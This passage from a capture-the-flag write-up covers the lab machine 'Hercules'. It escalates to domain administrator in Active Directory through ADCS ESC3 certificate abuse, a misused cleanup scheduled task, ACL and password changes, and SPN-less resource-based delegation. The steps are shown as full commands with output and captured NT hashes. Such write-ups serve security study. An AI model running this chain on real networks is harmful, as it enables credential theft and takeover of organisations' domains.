[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'CA-HERCULES' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'CA-HERCULES'
[*] Checking web enrollment for CA 'CA-HERCULES' @ 'dc.hercules.htb'
[*] Saving text output to '20260225224216_Certipy.txt'
[*] Wrote text output to '20260225224216_Certipy.txt'

```

We can then check the text file to see what certificates we can enroll to as a member of the group  `Smartcard Operators` and we can find this.

```
  23
    Template Name                       : EnrollmentAgent
    Display Name                        : Enrollment Agent
    Certificate Authorities             : CA-HERCULES
    Enabled                             : True
--
    Permissions
      Enrollment Permissions
        Enrollment Rights               : HERCULES.HTB\Smartcard Operators
                                          HERCULES.HTB\Domain Admins
                                          HERCULES.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : HERCULES.HTB\Enterprise Admins
        Full Control Principals         : HERCULES.HTB\Domain Admins
                                          HERCULES.HTB\Enterprise Admins
        Write Owner Principals          : HERCULES.HTB\Domain Admins
                                          HERCULES.HTB\Enterprise Admins
        Write Dacl Principals           : HERCULES.HTB\Domain Admins
                                          HERCULES.HTB\Enterprise Admins
        Write Property Enroll           : HERCULES.HTB\Domain Admins
                                          HERCULES.HTB\Enterprise Admins
    [+] User Enrollable Principals      : HERCULES.HTB\Smartcard Operators
    [!] Vulnerabilities
      ESC3                              : Template has Certificate Request Agent EKU set.
```

I read this blog post about ESC3 before beginning [here](https://www.vaadata.com/blog/ad-cs-security-understanding-and-exploiting-esc-techniques/#aioseo-analysis-of-the-required-templates) 
After that I requested a certificate for the vulnerable template as the user that **fernando.r**.

```
[Feb 25, 2026 - 23:42:54 (CET)] exegol-D3xt3R hercules # certipy req -u "fernando.r@hercules.htb" -p 'Pwn3d12345!' -k -target dc.hercules.htb -template  EnrollmentAgent -ca ca-hercules -target-ip 10.129.242.196 -dc-ip 10.129.242.196
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[!] DC host (-dc-host) not specified and Kerberos authentication is used. This might fail
[*] Requesting certificate via RPC
[*] Request ID is 11
[*] Successfully requested certificate
[*] Got certificate with UPN 'fernando.r@hercules.htb'
[*] Certificate object SID is 'S-1-5-21-1889966460-2597381952-958560702-1121'
[*] Saving certificate and private key to 'fernando.r.pfx'
```

After getting the certificate I then tried to impersonate several users (admin,administrator..etc) to enroll in another certificate on behalf of them, but I wasn't sucessfull, due to the users being protected, I got the certificate for another user in Remote Management Group, `ashley.b`.

```
[Feb 26, 2026 - 00:14:54 (CET)] exegol-D3xt3R hercules # certipy -debug req -u 'fernando.r@hercules.htb' -k -no-pass -target dc.hercules.htb -target-ip 10.129.242.196 -ca CA-HERCULES -template UserSignature -on-behalf-of 'HERCULES\ashley.b' -pfx fernando.r.pfx -dcom
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[+] Domain retrieved from CCache: HERCULES.HTB
<REDACTED>
[+] Attempting to write data to 'ashley.b.pfx'
[+] Data written to 'ashley.b.pfx'
[*] Wrote certificate and private key to 'ashley.b.pfx'

```

I got the hash for the user.

```
[Feb 26, 2026 - 00:15:34 (CET)] exegol-D3xt3R hercules # certipy auth  -pfx ashley.b.pfx -dc-ip 10.129.242.196                                                          
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'ashley.b@hercules.htb'
[*]     Security Extension SID: 'S-1-5-21-1889966460-2597381952-958560702-1135'
[*] Using principal: 'ashley.b@hercules.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ashley.b.ccache'
[*] Wrote credential cache to 'ashley.b.ccache'
[*] Trying to retrieve NT hash for 'ashley.b'
[*] Got hash for 'ashley.b@hercules.htb': aad3b435b51404eeaad3b435b51404ee:1e719fbfddd226da74f644eac9df7fd2
```

Let's get a TGT and connect to the box as the user **ashley.b**.
```
[Feb 26, 2026 - 01:02:23 (CET)] exegol-D3xt3R hercules # python3 winrmexec/evil_winrmexec.py -k -no-pass -ssl dc.hercules.htb
[*] '-target_ip' not specified, using dc.hercules.htb
[*] '-port' not specified, using 5986
[*] '-url' not specified, using https://dc.hercules.htb:5986/wsman
[*] using domain and username from ccache: HERCULES.HTB\ashley.b
[*] '-spn' not specified, using HTTP/dc.hercules.htb@HERCULES.HTB
[*] '-dc-ip' not specified, using HERCULES.HTB
[*] requesting TGS for HTTP/dc.hercules.htb@HERCULES.HTB

PS C:\Users\ashley.b\Documents> whoami
hercules\ashley.b

```

## Root 

Once logged in, I found a custom Scripts folder in `C:\Users\ashley.b`, and a powershell script accompanied with a mail directory.

```powershell
PS C:\Users\ashley.b\desktop> ls


    Directory: C:\Users\ashley.b\desktop


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
d-----         12/4/2024  11:45 AM                Mail                                                                  
-a----         12/4/2024  11:45 AM            102 aCleanup.ps1                                                          

PS C:\Users\ashley.b\desktop> cat aCleanup.ps1
Start-ScheduledTask -TaskName "Password Cleanup"

```

We can see that the scripts starts a scheduled task called **Password Cleanup**, the user can run the scheduled task which is very valuable in our case.
Here is what I found in the custom **Scripts** folder.

```powershell
PS C:\Users\ashley.b\scripts> ls


    Directory: C:\Users\ashley.b\scripts


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
-a----         12/4/2024  11:02 AM           1370 cleanup.ps1                                                           


PS C:\Users\ashley.b\scripts> cat cleanup.ps1
function CanPasswordChangeIn {
    param ($ace)
    if($ace.ActiveDirectoryRights -match "ExtendedRight|GenericAll"){
        return $true
    }
    return $false
}

function CanChangePassword {
    param ($target, $object)

    $acls = (Get-Acl -Path "AD:$target").Access
    foreach($ace in $acls){
        if(($ace.IdentityReference -eq $object) -and (CanPasswordChangeIn $ace)){
            return $true
        }
    }
    return $false
}

function CleanArtifacts {
    param($Object)

    Set-ADObject -Identity $Object -Clear "adminCount"
    $acl = Get-Acl -Path "AD:$Object"
    $acl.SetAccessRuleProtection($False, $False)
    Set-Acl -Path "AD:$Object" -AclObject $acl
}

$group = "HERCULES\IT Support"
$objects = (Get-ADObject -Filter * -SearchBase "OU=DCHERCULES,DC=HERCULES,DC=HTB").DistinguishedName
$Path = "C:\Users\ashley.b\Scripts\log.txt"
Set-Content -Path $Path -Value ""

foreach($object in $objects){
    if(CanChangePassword $object $group){
        $Members = (Get-ADObject -Filter * -SearchBase $object | Where-Object { $_.DistinguishedName -ne $object }).DistinguishedName

        foreach($DN in $Members){
            try {
                CleanArtifacts $DN
            } 
            catch {
                $_.Exception.Message | Out-File $Path -Append
            }
            "Cleanup : $DN" | Out-File $Path -Append
        }
    }
}

```

### Checking the scheduled task

I looked what was the scheduled task running and it didn't turn out the script that we can control or else that would be too easy.

```powershell
PS C:\Users\ashley.b\scripts> schtasks /query /fo LIST /v | findstr Password
TaskName:                             \Password Cleanup
Task To Run:                          powershell.exe -File "C:\Users\Administrator\AppData\Local\Windows\Password Cleanup.ps1"
```

I tried running the script **cleanup.ps1**, and the script turned out to be a replica of the main script used in the scheduled task, I arrived to that conclusion after inspecting the log.txt after running the scheduled task and the running the script in the scripts folder.

```powershell
.PS C:\Users\ashley.b\scripts> .\cleanup.ps1
ls
cat loPS C:\Users\ashley.b\scripts> ls


    Directory: C:\Users\ashley.b\scripts


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
-a----         12/4/2024  11:02 AM           1370 cleanup.ps1                                                           
-a----         2/27/2026   1:07 AM           2236 log.txt                                                               


PS C:\Users\ashley.b\scripts> cat log.txt

Insufficient access rights to perform the operation

Cleanup : CN=Will Smith,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Zeke Solomon,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Adriana Italia,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Tish Ckenvkitch,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Jennifer Ankton,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Shae Jones,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Joel Conwell,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Insufficient access rights to perform the operation

Cleanup : CN=Jacob Bentley,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb


PS C:\Users\ashley.b\scripts> del log.txt
PS C:\Users\ashley.b\scripts> ..\desktop\aCleanup.ps1
PS C:\Users\ashley.b\scripts> ls


    Directory: C:\Users\ashley.b\scripts


Mode                 LastWriteTime         Length Name                                                                  
----                 -------------         ------ ----                                                                  
-a----         12/4/2024  11:02 AM           1370 cleanup.ps1                                                           
-a----         2/27/2026   1:07 AM            518 log.txt                                                               


PS C:\Users\ashley.b\scripts> cat log.txt

Cleanup : CN=Will Smith,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Zeke Solomon,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Adriana Italia,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Tish Ckenvkitch,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Jennifer Ankton,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Shae Jones,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Joel Conwell,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Jacob Bentley,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb


PS C:\Users\ashley.b\scripts>


```

What does the script actually do though?
The script loops over every object in the environment, and then checks if the **IT Support** Group is granted an ACE(Access Control Entry) over the object either GenericAll or ExtendedRight(which includes the forceChangePassword permession) and clears the **adminCount** attribute, which makes a protected user to be unprotected.
### Delegation Permissions Enumeration 

At this point, I really didn't know what to do, I went back to the user auditor as he's the only the user that I knew of that could grant the IT Support the GenericAll privileges over the Forest Migration OU.

![[Pasted image 20260225215351.png]]

The user `IIS_Administrator` is part of the Forest Migration OU, and I know that he shows up as group but he's disabled and protected so bloodhound couldn't identify it very well I guess that's why it came up as a group.
I already tried resetting the password and enabling the user as the user `auditor` I wasn't successful before due to insufficient rights, but running this as SYSTEM, we will be able to recover the account.
The user account `iis_websever$` can  do spn-less resource based delegation to the domain controller, so we can forge a ticket as the administrator to get the root flag.

```bash
[Feb 25, 2026 - 21:40:45 (CET)] exegol-D3xt3R hercules # findDelegation.py hercules.htb/auditor -hashes ':a9285c625af80519ad784729655ff325' -dc-ip 10.129.242.196 -k -dc-host dc.hercules.htb
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

AccountName     AccountType  DelegationType              DelegationRightsTo  SPN Exists 
--------------  -----------  --------------------------  ------------------  ----------
iis_webserver$  Person       Resource-Based Constrained  DC$                 No         
DC$             Computer     Unconstrained               N/A                 Yes   
```

### Getting access to `iis_webserver$`

We will start with getting a ticket for **auditor** and then grant the **IT Support** group **GenericAll** over the target OU which is **Forest Migration**.

```
[Feb 26, 2026 - 16:57:43 (CET)] exegol-D3xt3R hercules # getTGT.py hercules.htb/auditor -hashes ':a9285c625af80519ad784729655ff325' -dc-ip 10.129.4.68              
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in auditor.ccache
[Feb 26, 2026 - 16:58:00 (CET)] exegol-D3xt3R hercules # export KRB5CCNAME=auditor.ccache 

[Feb 26, 2026 - 16:58:11 (CET)] exegol-D3xt3R hercules # bloodyAD --host dc.hercules.htb --domain hercules.htb --dc-ip 10.129.4.68 -k add genericAll 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb' 'IT Support'

[+] IT Support has now GenericAll on OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

```

After this we go back to the **ashley.b** WINRM session and run the scheduled task.

```
PS C:\Users\ashley.b\desktop> .\aCleanup.ps1
PS C:\Users\ashley.b\desktop> cd ..\scripts
PS C:\Users\ashley.b\scripts> cat log.txt

Cleanup : CN=James Silver,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Anthony Rudd,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=WINSRV01-2016,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=WINSRV02-2016,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=WINSRV03-2016,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=ENTERPRISE01-8.1,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=ENTERPRISE02-8.1,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Windows Computer Administrators,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=IIS_Administrator,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Taylor Maxwell,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Fernando Rodriguez,OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Will Smith,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Zeke Solomon,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Adriana Italia,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Tish Ckenvkitch,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Jennifer Ankton,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Shae Jones,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Joel Conwell,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb

Cleanup : CN=Jacob Bentley,OU=Engineering Department,OU=DCHERCULES,DC=hercules,DC=htb


```

And bingo, we got cleaned up the protection that the user **IIS_Administrator** had.
Now we can reset the password for the account and re-enable it.

```
[Feb 26, 2026 - 17:04:26 (CET)] exegol-D3xt3R hercules # bloodyAD --host dc.hercules.htb --domain hercules.htb --dc-ip 10.129.4.68 -k add genericAll 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb' auditor
bloodyAD --host dc.hercules.htb --domain hercules.htb --dc-ip 10.129.4.68 -k set owner 'OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb' auditor
bloodyAD -d hercules.htb --host dc.hercules.htb -k set password 'iis_administrator' 'Pwn3d12345!'
bloodyAD -d hercules.htb --host dc.hercules.htb -k remove uac 'iis_administrator' -f ACCOUNTDISABLE
[+] auditor has now GenericAll on OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb
[+] Old owner S-1-5-21-1889966460-2597381952-958560702-512 is now replaced by auditor on OU=Forest Migration,OU=DCHERCULES,DC=hercules,DC=htb
[+] Password changed successfully!
[-] ['ACCOUNTDISABLE'] property flags removed from iis_administrator's userAccountControl

```

And just like that we got the password reset, now we can **forcePasswordChange** of the user `iis_webserver$`.

```
[Feb 26, 2026 - 17:07:30 (CET)] exegol-D3xt3R hercules # getTGT.py hercules.htb/iis_administrator:'Pwn3d12345!' -dc-ip 10.129.4.68   
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in iis_administrator.ccache
[Feb 26, 2026 - 17:07:49 (CET)] exegol-D3xt3R hercules # export KRB5CCNAME=iis_administrator.ccache
[Feb 26, 2026 - 17:08:02 (CET)] exegol-D3xt3R hercules # bloodyAD -d hercules.htb --host dc.hercules.htb -k set password 'iis_webserver$' 'Pwn3d12345!'

[+] Password changed successfully!

```

So at this point I got a TGT for the `iis_webserver$` account and tried to get a service ticket to impersonate the Administrator user but it wouldn't work.
Since the user **iis_webserver$** doesn't have an SPN, we will abuse SPN-less Resource Based Delegation.
In order for this to work, we will use the `-u2u` ( User to User) authentication to get a service ticket and impersonate the Administrator.
In order for this to work, we need to change the hash for the account `iis_webserver$` to match the `Ticket Session Key` in the TGT, and we need to request the TGT using the NT hash (md4(password)). We can use CyberChef to get the NT hash for the password.
So we need to use impacket's tool, changepassowrd to change the `iis_webserver$` account to match the TGT's Session Key. 
And lastly we will get a service ticket as the `Administrator` and abuse RBCD without needing an SPN.
I know it doesn't make a lot of sense, but so does windows.
Here is what I did.
I got the ticket using the NT hash and read the Ticket Session Key using `describeTicket.py`.

```
[Feb 26, 2026 - 23:10:04 (CET)] exegol-D3xt3R hercules # getTGT.py hercules.htb/iis_webserver$ -hashes ':DC798898536835EAEA64BC8F08833708' -dc-ip 10.129.4.68 
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Saving ticket in iis_webserver$.ccache
[Feb 26, 2026 - 23:10:08 (CET)] exegol-D3xt3R hercules # describeTicket.py iis_webserver$.ccache                                             


Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 


[*] Ticket Session Key            : 8a99a19047836373eea79c38c59a8757
<REDACTED>

```

Changed the hash for the account and verified the validity of the new hash.

```
[Feb 26, 2026 - 23:15:00 (CET)] exegol-D3xt3R hercules # changepasswd.py -newhashes :8a99a19047836373eea79c38c59a8757 hercules.htb/'iis_webserver$':'Pwn3d12345!'@dc.hercules.htb  -k
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Changing the password of hercules.htb\iis_webserver$
[*] Connecting to DCE/RPC as hercules.htb\iis_webserver$
[*] Password was changed successfully.
[!] User might need to change their password at next logon because we set hashes (unless password never expires is set).
[Feb 26, 2026 - 23:15:09 (CET)] exegol-D3xt3R hercules # nxc smb dc.hercules.htb  -u 'iis_webserver$' -H '8a99a19047836373eea79c38c59a8757'  -k -d hercules.htb 
SMB         dc.hercules.htb 445    dc               [*]  x64 (name:dc) (domain:hercules.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB         dc.hercules.htb 445    dc               [+] hercules.htb\iis_webserver$:8a99a19047836373eea79c38c59a8757 

```

Got the service ticket and logged in as the Administrator user.

```
[Feb 26, 2026 - 23:15:43 (CET)] exegol-D3xt3R hercules # getST.py -u2u -impersonate 'Administrator' -spn 'cifs/dc.hercules.htb' 'hercules.htb/IIS_Webserver$' -k -no-pass -dc-ip 10.129.4.68
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies 

[*] Impersonating Administrator
[*] Requesting S4U2self+U2U
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_dc.hercules.htb@HERCULES.HTB.ccache
[Feb 26, 2026 - 23:15:56 (CET)] exegol-D3xt3R hercules # export KRB5CCNAME=Administrator@cifs_dc.hercules.htb@HERCULES.HTB.ccache                                                           
[Feb 26, 2026 - 23:16:14 (CET)] exegol-D3xt3R hercules # python3 winrmexec/evil_winrmexec.py -k -no-pass -ssl dc.hercules.htb                 
[*] '-target_ip' not specified, using dc.hercules.htb
[*] '-port' not specified, using 5986
[*] '-url' not specified, using https://dc.hercules.htb:5986/wsman
[*] using domain and username from ccache: hercules.htb\Administrator
[*] '-spn' not specified, using HTTP/dc.hercules.htb@hercules.htb
[*] '-dc-ip' not specified, using hercules.htb

PS C:\Users\Administrator\Documents> whoami
hercules\administrator
PS C:\Users\Administrator\Documents> cat \users\admin\desktop\root.txt
<REDACTED>

```

The hardest machine I ever pwned!